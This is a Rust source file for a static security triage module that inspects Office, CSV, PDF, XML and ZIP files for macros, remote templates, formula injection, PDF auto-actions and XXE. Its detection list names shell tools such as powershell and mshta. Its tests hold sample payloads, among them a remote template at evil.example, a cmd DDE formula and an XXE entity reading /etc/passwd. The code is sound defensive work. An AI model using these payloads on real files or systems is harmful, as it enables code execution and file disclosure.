// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (c) masanork
// Additional terms under AGPL-3.0 section 7(b): see NOTICE.
//! Static pre-open security triage for untrusted OOXML, CSV, and PDF files.
//!
//! Performs read-only inspection without executing macros/scripts or fetching
//! external URLs:
//! - OOXML: external `TargetMode="External"` relationships (Remote Template
//!   Injection, external links), VBA/OLE/ActiveX parts, `veryHidden` sheets,
//!   and DDE / command-execution formulas.
//! - CSV: spreadsheet formula injection (`=CMD|`, `=HYPERLINK(`, `+`/`-`/`@`).
//! - PDF: `/JavaScript`, `/JS`, `/Launch`, `/OpenAction`, `/AA`, `/EmbeddedFiles`,
//!   `/XFA`, `/RichMedia`, and external `/URI` targets.

use ibis_ooxml::package::Package;
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TriageSeverity {
    Low,
    Medium,
    High,
}

impl TriageSeverity {
    pub fn label(self) -> &'static str {
        match self {
            Self::High => "High",
            Self::Medium => "Medium",
            Self::Low => "Low",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TriageSignal {
    pub severity: TriageSeverity,
    pub category: String,
    pub location: String,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TriageReport {
    pub format: String,
    pub risk_level: String,
    pub signals: Vec<TriageSignal>,
}

impl TriageReport {
    fn from_signals(format: &str, signals: Vec<TriageSignal>) -> Self {
        let risk_level = if signals.iter().any(|s| s.severity == TriageSeverity::High) {
            "High"
        } else if signals.iter().any(|s| s.severity == TriageSeverity::Medium) {
            "Medium"
        } else if !signals.is_empty() {
            "Low"
        } else {
            "Clean"
        };
        Self {
            format: format.to_string(),
            risk_level: risk_level.to_string(),
            signals,
        }
    }

    pub fn to_markdown(&self) -> String {
        let mut out = format!(
            "### Static Triage Report ({} — Risk: {})\n\n",
            self.format, self.risk_level
        );
        if self.signals.is_empty() {
            out.push_str("No suspicious static indicators detected.\n");
            return out;
        }
        out.push_str("| Severity | Category | Location | Detail |\n| --- | --- | --- | --- |\n");
        for s in &self.signals {
            out.push_str(&format!(
                "| {} | {} | `{}` | {} |\n",
                s.severity.label(),
                s.category.replace('|', "\\|"),
                s.location.replace('`', ""),
                s.detail.replace('|', "\\|")
            ));
        }
        out
    }
}

fn extract_xml_attr<'a>(tag: &'a str, attr: &str) -> Option<&'a str> {
    let needle_dq = format!("{attr}=\"");
    if let Some(pos) = tag.find(&needle_dq) {
        let rest = &tag[pos + needle_dq.len()..];
        if let Some(end) = rest.find('"') {
            return Some(&rest[..end]);
        }
    }
    let needle_sq = format!("{attr}='");
    if let Some(pos) = tag.find(&needle_sq) {
        let rest = &tag[pos + needle_sq.len()..];
        if let Some(end) = rest.find('\'') {
            return Some(&rest[..end]);
        }
    }
    None
}

fn is_dangerous_formula(formula: &str) -> bool {
    let lower = formula.trim().to_ascii_lowercase();
    lower.contains("cmd|")
        || lower.contains("powershell")
        || lower.contains("mshta")
        || lower.contains("wscript")
        || lower.starts_with("hyperlink(")
        || lower.starts_with("=hyperlink(")
        || lower.starts_with("webservice(")
        || lower.starts_with("=webservice(")
        || lower.starts_with("importxml(")
        || lower.starts_with("=importxml(")
}

/// Perform static pre-open security triage on an OOXML package (DOCX/XLSX/PPTX).
pub fn triage_ooxml_bytes(bytes: &[u8]) -> Result<TriageReport, String> {
    let pkg = Package::open(bytes.to_vec()).map_err(|e| format!("OOXML package error: {e}"))?;
    let mut signals = Vec::new();

    for name in pkg.names() {
        let lower_name = name.to_ascii_lowercase();

        // 1. Macro / OLE / ActiveX parts
        if lower_name.ends_with("vbaproject.bin") {
            signals.push(TriageSignal {
                severity: TriageSeverity::High,
                category: "VBA Macro".to_string(),
                location: name.to_string(),
                detail: "Embedded VBA macro project detected".to_string(),
            });
        } else if lower_name.contains("embeddings/oleobject") {
            signals.push(TriageSignal {
                severity: TriageSeverity::Medium,
                category: "Embedded OLE".to_string(),
                location: name.to_string(),
                detail: "Embedded OLE object detected".to_string(),
            });
        } else if lower_name.contains("activex/") {
            signals.push(TriageSignal {
                severity: TriageSeverity::High,
                category: "ActiveX Control".to_string(),
                location: name.to_string(),
                detail: "Embedded ActiveX control detected".to_string(),
            });
        }

        // 2. External relationships (Remote Template Injection, external links)
        if lower_name.ends_with(".rels")
            && let Some(raw) = pkg.read(name).ok()
            && let Ok(xml) = String::from_utf8(raw)
        {
            for chunk in xml.split("<Relationship").skip(1) {
                let tag = chunk.split('>').next().unwrap_or("");
                if extract_xml_attr(tag, "TargetMode")
                    .is_some_and(|m| m.eq_ignore_ascii_case("External"))
                {
                    let target = extract_xml_attr(tag, "Target").unwrap_or("(unknown)");
                    let rel_type = extract_xml_attr(tag, "Type").unwrap_or("");
                    let (sev, cat) = if rel_type.contains("attachedTemplate") {
                        (TriageSeverity::High, "Remote Template Injection")
                    } else if rel_type.contains("externalLink") || rel_type.contains("oleObject") {
                        (TriageSeverity::High, "External Object/Link")
                    } else {
                        (TriageSeverity::Low, "External Relationship")
                    };
                    signals.push(TriageSignal {
                        severity: sev,
                        category: cat.to_string(),
                        location: name.to_string(),
                        detail: format!("External target: {target}"),
                    });
                }
            }
        }

        // 3. Hidden / veryHidden sheets in XLSX
        if lower_name == "xl/workbook.xml"
            && let Some(raw) = pkg.read(name).ok()
            && let Ok(xml) = String::from_utf8(raw)
        {
            for chunk in xml.split("<sheet ").skip(1) {
                let tag = chunk.split('>').next().unwrap_or("");
                if let Some(state) = extract_xml_attr(tag, "state")
                    && (state == "hidden" || state == "veryHidden")
                {
                    let sheet_name = extract_xml_attr(tag, "name").unwrap_or("(unnamed)");
                    signals.push(TriageSignal {
                        severity: if state == "veryHidden" {
                            TriageSeverity::Medium
                        } else {
                            TriageSeverity::Low
                        },
                        category: "Hidden Sheet".to_string(),
                        location: name.to_string(),
                        detail: format!("Sheet '{sheet_name}' has state=\"{state}\""),
                    });
                }
            }
        }

        // 4. Dangerous formulas in XLSX worksheets
        if lower_name.starts_with("xl/worksheets/")
            && lower_name.ends_with(".xml")
            && let Some(raw) = pkg.read(name).ok()
            && let Ok(xml) = String::from_utf8(raw)
        {
            for chunk in xml.split("<f>").skip(1) {
                if let Some(formula) = chunk.split("</f>").next()
                    && is_dangerous_formula(formula)
                {
                    signals.push(TriageSignal {
                        severity: TriageSeverity::High,
                        category: "Dangerous Formula".to_string(),
                        location: name.to_string(),
                        detail: format!("Formula: {}", formula.chars().take(120).collect::<String>()),
                    });
                }
            }
        }
    }

    Ok(TriageReport::from_signals("OOXML", signals))
}

fn split_csv_line(line: &str) -> Vec<String> {
    let mut cells = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '"' if in_quotes => {
                if chars.peek() == Some(&'"') {
                    cur.push('"');
                    chars.next();
                } else {
                    in_quotes = false;
                }
            }
            '"' if cur.is_empty() => in_quotes = true,
            ',' if !in_quotes => {
                cells.push(std::mem::take(&mut cur));
            }
            _ => cur.push(c),
        }
    }
    cells.push(cur);
    cells
}

/// Perform static pre-open security triage on CSV bytes for formula injection.
pub fn triage_csv_bytes(bytes: &[u8]) -> TriageReport {
    let text = String::from_utf8_lossy(bytes);
    let mut signals = Vec::new();

    for (row_idx, line) in text.lines().enumerate() {
        for (col_idx, cell) in split_csv_line(line).into_iter().enumerate() {
            let trimmed = cell.trim_start_matches([' ', '\t', '\r']);
            if trimmed.is_empty() {
                continue;
            }
            let first = trimmed.chars().next().unwrap_or_default();
            if matches!(first, '=' | '+' | '-' | '@') {
                // Skip simple negative numbers like -123.45
                if (first == '-' || first == '+')
                    && trimmed[1..].trim().parse::<f64>().is_ok()
                {
                    continue;
                }
                let sev = if is_dangerous_formula(trimmed) {
                    TriageSeverity::High
                } else {
                    TriageSeverity::Medium
                };
                signals.push(TriageSignal {
                    severity: sev,
                    category: "CSV Formula Injection".to_string(),
                    location: format!("row {}, col {}", row_idx + 1, col_idx + 1),
                    detail: format!(
                        "Cell starts with '{}': {}",
                        first,
                        trimmed.chars().take(80).collect::<String>()
                    ),
                });
            }
        }
    }

    TriageReport::from_signals("CSV", signals)
}

/// Perform static pre-open security triage on PDF bytes for active actions & embedded payloads.
pub fn triage_pdf_bytes(bytes: &[u8]) -> TriageReport {
    let text = String::from_utf8_lossy(bytes);
    let mut signals = Vec::new();

    let checks: &[(&str, TriageSeverity, &str, &str)] = &[
        ("/JavaScript", TriageSeverity::High, "PDF JavaScript", "Contains /JavaScript action"),
        ("/JS", TriageSeverity::High, "PDF JavaScript", "Contains /JS action"),
        ("/Launch", TriageSeverity::High, "PDF Launch Action", "Contains /Launch action (external process)"),
        ("/OpenAction", TriageSeverity::Medium, "PDF Auto-Action", "Contains /OpenAction trigger on open"),
        ("/AA", TriageSeverity::Medium, "PDF Auto-Action", "Contains /AA (Additional Actions)"),
        ("/EmbeddedFiles", TriageSeverity::Medium, "PDF Embedded File", "Contains /EmbeddedFiles"),
        ("/XFA", TriageSeverity::Medium, "PDF XFA Form", "Contains /XFA dynamic form"),
        ("/RichMedia", TriageSeverity::Medium, "PDF RichMedia", "Contains /RichMedia annotation"),
    ];

    for (needle, sev, cat, detail) in checks {
        let count = text.match_indices(needle).count();
        if count > 0 {
            signals.push(TriageSignal {
                severity: *sev,
                category: (*cat).to_string(),
                location: format!("{needle} (x{count})"),
                detail: (*detail).to_string(),
            });
        }
    }

    let uri_count = text.match_indices("/URI").count();
    if uri_count > 0 {
        signals.push(TriageSignal {
            severity: TriageSeverity::Low,
            category: "PDF External URI".to_string(),
            location: format!("/URI (x{uri_count})"),
            detail: format!("Detected {uri_count} /URI action reference(s)"),
        });
    }

    TriageReport::from_signals("PDF", signals)
}

fn triage_report_from_xml_audit(
    format: &str,
    report: sorane_xml::XmlSecurityAuditReport,
) -> TriageReport {
    let signals = report
        .findings
        .into_iter()
        .map(|f| {
            let severity = match f.severity {
                sorane_xml::SecuritySeverity::Critical | sorane_xml::SecuritySeverity::High => {
                    TriageSeverity::High
                }
                sorane_xml::SecuritySeverity::Medium => TriageSeverity::Medium,
                sorane_xml::SecuritySeverity::Low => TriageSeverity::Low,
            };
            TriageSignal {
                severity,
                category: format!("{:?}", f.code),
                location: f.location.unwrap_or_else(|| "xml".to_owned()),
                detail: f.message,
            }
        })
        .collect();
    TriageReport::from_signals(format, signals)
}

/// Perform static XXE, XInclude, XSLT, encoding, and XSW security triage on XML/SVG bytes
/// via `sorane-xml` 1.1.
pub fn triage_xml_bytes(bytes: &[u8]) -> TriageReport {
    triage_report_from_xml_audit("XML", sorane_xml::audit_xml_security(bytes))
}

/// Perform static ZIP-slip, ZIP-bomb, and embedded XML/XSLT security triage on ZIP bytes
/// via `sorane-xml` 1.1.
pub fn triage_zip_bytes(bytes: &[u8]) -> TriageReport {
    triage_report_from_xml_audit("ZIP", sorane_xml::audit_zip_security(bytes))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn triages_ooxml_remote_template_and_very_hidden_sheet() {
        let opened = crate::markdown::open_markdown(b"# Test\n".to_vec()).unwrap();
        let base_docx = opened
            .source
            .save(&opened.presentation, crate::SaveOptions::default())
            .unwrap();
        let mut pkg = Package::open(base_docx).unwrap();
        pkg.set_bytes(
            "word/_rels/settings.xml.rels",
            br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
                <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>
            </Relationships>"#.to_vec(),
        );
        pkg.set_bytes(
            "xl/workbook.xml",
            br#"<workbook><sheets><sheet name="Secret" sheetId="1" state="veryHidden"/></sheets></workbook>"#.to_vec(),
        );
        let bytes = pkg.save(ibis_ooxml::SaveOptions::default()).unwrap();

        let report = triage_ooxml_bytes(&bytes).unwrap();
        assert_eq!(report.risk_level, "High");
        assert!(report
            .signals
            .iter()
            .any(|s| s.category == "Remote Template Injection"));
        assert!(report.signals.iter().any(|s| s.category == "Hidden Sheet"));
    }

    #[test]
    fn triages_csv_formula_injection_and_ignores_negative_numbers() {
        let csv = b"name,amount,note\nalice,-42.5,ok\nbob,10,=cmd|'/C calc'!A0\n";
        let report = triage_csv_bytes(csv);
        assert_eq!(report.risk_level, "High");
        assert_eq!(report.signals.len(), 1);
        assert_eq!(report.signals[0].category, "CSV Formula Injection");
        assert_eq!(report.signals[0].location, "row 3, col 3");
    }

    #[test]
    fn triages_pdf_javascript_and_launch_actions() {
        let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch << >> >> endobj\n";
        let report = triage_pdf_bytes(pdf);
        assert_eq!(report.risk_level, "High");
        assert!(report.signals.iter().any(|s| s.category == "PDF JavaScript"));
        assert!(report
            .signals
            .iter()
            .any(|s| s.category == "PDF Launch Action"));
        assert!(report
            .signals
            .iter()
            .any(|s| s.category == "PDF Auto-Action"));
    }

    #[test]
    fn triages_xml_and_zip_via_sorane_xml_security_audit() {
        let benign = br#"<?xml version="1.0" encoding="UTF-8"?><Notice><Body>OK</Body></Notice>"#;
        let benign_report = triage_xml_bytes(benign);
        assert_eq!(benign_report.risk_level, "Clean");
        assert!(benign_report.signals.is_empty());

        let xxe = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<Notice>&xxe;</Notice>"#;
        let xxe_report = triage_xml_bytes(xxe);
        assert_eq!(xxe_report.risk_level, "High");
        assert!(!xxe_report.signals.is_empty());

        let mut writer = ibis_ooxml::zip::Writer::new();
        writer
            .add("evil.xml", ibis_ooxml::zip::EntryMeta::new(), xxe)
            .unwrap();
        let zip = writer.finish().unwrap();
        let zip_report = triage_zip_bytes(&zip);
        assert_eq!(zip_report.risk_level, "High");
        assert!(!zip_report.signals.is_empty());
    }
}
